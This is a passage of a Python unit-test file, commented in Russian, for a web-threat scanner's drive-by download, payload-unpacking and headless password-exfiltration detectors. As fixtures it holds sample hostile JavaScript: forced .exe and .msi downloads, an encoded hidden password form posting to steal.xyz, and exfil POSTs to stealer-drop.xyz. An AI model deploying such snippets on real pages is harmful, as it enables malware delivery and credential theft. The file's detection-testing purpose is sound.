        from backend.headless import HeadlessInspectResult, evaluate_headless_telemetry

        # 1) Минифицированный бандл с location.href=e.url и строкой "resource.img" + regex пробелов \x09\x0a\x0b\x0c\x0d\x20
        apollo_bundle = (
            'function nav(e){location.href=e.url}'
            'var cfg={icon:"resource.img",ws:/[\\x09\\x0a\\x0b\\x0c\\x0d\\x20]+/g};'
            'var blobUrl=URL.createObjectURL(new Blob(["ok"]));'
        )
        unpacked = unpack_content("https://app.apollo.io/", "<html><body>App</body></html>", [apollo_bundle])
        self.assertEqual(unpacked.unpacked_fragments, [])

        js_apollo = analyze_js("<html><body>App</body></html>", [apollo_bundle], unpacked.unpacked_fragments, False)
        self.assertNotIn("JS_DRIVE_BY_DOWNLOAD", {f.id for f in js_apollo.findings})

        # 2) Реальный Drive-by Download (a.download="patch.exe" и location.href="https://evil.xyz/drop.exe") ловится!
        for malicious_dl_js in (
            'const a=document.createElement("a");a.download="Invoice_Update.exe";a.click();',
            'window.location.href = "https://cdn-drop.xyz/installer.msi?v=1";',
        ):
            with self.subTest(malicious_dl=malicious_dl_js):
                js_bad = analyze_js("", [malicious_dl_js], [], False)
                self.assertIn("JS_DRIVE_BY_DOWNLOAD", {f.id for f in js_bad.findings})

        # 3) Реальный hex-encoded payload (не пробелы!) по-прежнему распаковывается
        hex_payload_js = r'var s = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x63\x6f\x6d";'
        unpacked_hex = unpack_content("https://evil.example/", "", [hex_payload_js])
        self.assertTrue(any("https://evil.com" in frag for frag in unpacked_hex.unpacked_fragments))

        # 4) Headless POST в Sentry / Datadog / Auth0 на странице с полем пароля -> НЕТ HEADLESS_FOREIGN_POST_EXFIL
        hl_benign = HeadlessInspectResult(
            executed=True,
            dynamic_password_inputs=1,
            external_post_requests=[
                "https://sentry.io/api/222018/envelope/?sentry_version=7&sentry_key=abc",
                "https://browser-intake-datadoghq.com/api/v2/rum",
                "https://company.auth0.com/oauth/token",
            ],
        )
        evaluate_headless_telemetry(hl_benign, "https://app.apollo.io/#/login")
        self.assertNotIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_benign.findings})

        # 5) Headless POST на неизвестный домен (или по HTTP) со страницы с полем пароля -> HEADLESS_FOREIGN_POST_EXFIL!
        hl_evil = HeadlessInspectResult(
            executed=True,
            dynamic_password_inputs=1,
            external_post_requests=[
                "https://sentry.io/api/222018/envelope/",
                "https://stealer-drop.xyz/collect.php",
            ],
        )
        evaluate_headless_telemetry(hl_evil, "https://phish-portal.example/login")
        self.assertIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_evil.findings})

    # =========================================================================
    # 31. Доказательный скоринг (Evidence-Based): безвредный atob(JSON),
    #     Blob WebWorker в SPA и Tranco Top-10k / webhook-фильтр в Headless POST
    # =========================================================================
    def test_evidence_based_unpack_spa_worker_and_headless_tranco_post(self) -> None:
        import base64
        from backend.headless import HeadlessInspectResult, evaluate_headless_telemetry
        from backend.intel_feeds import intel_feeds

        # 1) Обычный atob() с JSON-конфигом (без форм/скриптов/угроз) -> SAFE (0), без UNPACK_HIDDEN_PAYLOAD
        cfg_b64 = base64.b64encode(b'{"theme":"dark","locale":"en-US","featureFlags":[1,2,3]}').decode("ascii")
        benign_atob_js = f'const cfg = JSON.parse(atob("{cfg_b64}")); console.log(cfg.theme);'
        score_cfg, verdict_cfg, _, ids_cfg = _run_static_pipeline(
            "https://saas-app.example/",
            "<html><body><h1>Dashboard</h1></body></html>",
            [benign_atob_js],
        )
        self.assertNotIn("UNPACK_HIDDEN_PAYLOAD", ids_cfg)
        self.assertEqual(verdict_cfg, "SAFE")
        self.assertEqual(score_cfg, 0)

        # 2) Вредоносный atob() со скрытой формой пароля -> UNPACK_HIDDEN_PAYLOAD + CRITICAL
        evil_b64 = base64.b64encode(b'<form action="https://steal.xyz"><input type="password"></form>').decode("ascii")
        evil_atob_js = f'document.body.innerHTML = atob("{evil_b64}");'
        score_ev, verdict_ev, _, ids_ev = _run_static_pipeline(
            "https://evil-loader.example/",
            "<html><body><h1>Loading</h1></body></html>",
            [evil_atob_js],
        )
        self.assertIn("UNPACK_HIDDEN_PAYLOAD", ids_ev)
        self.assertEqual(verdict_ev, "CRITICAL")
        self.assertGreaterEqual(score_ev, 80)

        # 3) Одиночный Blob WebWorker в обычном SPA -> SAFE (12, low), не ложный SUSPICIOUS
        worker_js = 'const w = new Worker(URL.createObjectURL(new Blob(["self.onmessage=()=>{}"])));'
        score_w, verdict_w, _, ids_w = _run_static_pipeline(
            "https://spa-editor.example/",
            "<html><body><h1>Editor</h1></body></html>",
            [worker_js],
        )
        self.assertIn("JS_DYNAMIC_WORKER_OR_IMPORT", ids_w)
        self.assertEqual(verdict_w, "SAFE")
        self.assertLessEqual(score_w, 15)

        # 4) Headless POST: Tranco Top-10k (не-UGC) HTTPS-домен -> безопасно,
        #    а Google Forms / webhook.site -> ПО-ПРЕЖНЕМУ HEADLESS_FOREIGN_POST_EXFIL
        orig_t = intel_feeds._tranco_domains
        orig_ts = intel_feeds._tranco_soft_domains
        try:
            intel_feeds.set_in_memory_feeds(tranco_domains={"cloudflare.com", "google.com"})
            hl_tranco = HeadlessInspectResult(
                executed=True,
                dynamic_password_inputs=1,
                external_post_requests=["https://beacon.cloudflare.com/rum"],
            )
            evaluate_headless_telemetry(hl_tranco, "https://enterprise-app.example/login")
            self.assertNotIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_tranco.findings})

            hl_webhook = HeadlessInspectResult(
                executed=True,
                dynamic_password_inputs=1,
                external_post_requests=[
                    "https://docs.google.com/forms/d/e/1FAIpQLScFakePhish/formResponse",
                ],
            )
            evaluate_headless_telemetry(hl_webhook, "https://phish-site.example/login")
            self.assertIn("HEADLESS_FOREIGN_POST_EXFIL", {f.id for f in hl_webhook.findings})
        finally:
            intel_feeds._tranco_domains = orig_t
            intel_feeds._tranco_soft_domains = orig_ts


if __name__ == "__main__":
    unittest.main()
